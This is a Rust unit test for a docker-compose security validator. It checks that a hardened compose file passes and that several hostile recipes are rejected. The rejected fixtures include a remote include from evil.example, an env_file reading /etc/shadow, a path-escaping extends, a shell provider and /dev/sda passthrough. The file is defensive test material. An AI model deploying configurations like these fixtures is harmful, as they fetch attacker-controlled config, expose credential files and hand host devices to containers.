use wpmmcc_core_bus::fade_runtime::validate_compose_recipe_security;

#[test]
fn t2_12_unified_fade_compose_validator_rejects_all_h03_and_req40_threats() {
    let valid_yaml = r#"
services:
  app:
    image: nginx:1.27-alpine
    security_opt:
      - no-new-privileges:true
    cap_drop:
      - ALL
    ports:
      - "127.0.0.1:18080:8080"
"#;
    assert!(validate_compose_recipe_security(valid_yaml).is_ok());

    // Previously bypassed the old weak line-by-line validator!
    for (case_name, bad_yaml) in [
        (
            "top-level provider",
            r#"
provider:
  type: shell
services:
  app:
    image: nginx:1.27-alpine
    ports:
      - "127.0.0.1:18080:8080"
"#,
        ),
        (
            "unpinned remote include",
            r#"
include:
  - https://evil.example/evil.yml
services:
  app:
    image: nginx:1.27-alpine
    ports:
      - "127.0.0.1:18080:8080"
"#,
        ),
        (
            "extends host escape",
            r#"
services:
  app:
    extends:
      file: ../../etc/base.yml
      service: base
    ports:
      - "127.0.0.1:18080:8080"
"#,
        ),
        (
            "env_file sensitive host path",
            r#"
services:
  app:
    image: nginx:1.27-alpine
    env_file:
      - /etc/shadow
    ports:
      - "127.0.0.1:18080:8080"
"#,
        ),
        (
            "spoofed wpmmcc.container_id label",
            r#"
services:
  app:
    image: nginx:1.27-alpine
    labels:
      wpmmcc.container_id: "ctr_other"
    ports:
      - "127.0.0.1:18080:8080"
"#,
        ),
        (
            "public 0.0.0.0 port bind",
            r#"
services:
  app:
    image: nginx:1.27-alpine
    ports:
      - "0.0.0.0:18080:8080"
"#,
        ),
        (
            "devices passthrough",
            r#"
services:
  app:
    image: nginx:1.27-alpine
    devices:
      - /dev/sda:/dev/sda
    ports:
      - "127.0.0.1:18080:8080"
"#,
        ),
    ] {
        let err = validate_compose_recipe_security(bad_yaml)
            .expect_err(&format!("case `{case_name}` MUST be rejected by unified validator"));
        assert!(
            err.message.contains("COMPOSE_SECURITY_REJECTED"),
            "case `{case_name}` missing COMPOSE_SECURITY_REJECTED prefix: {}",
            err.message
        );
    }
}
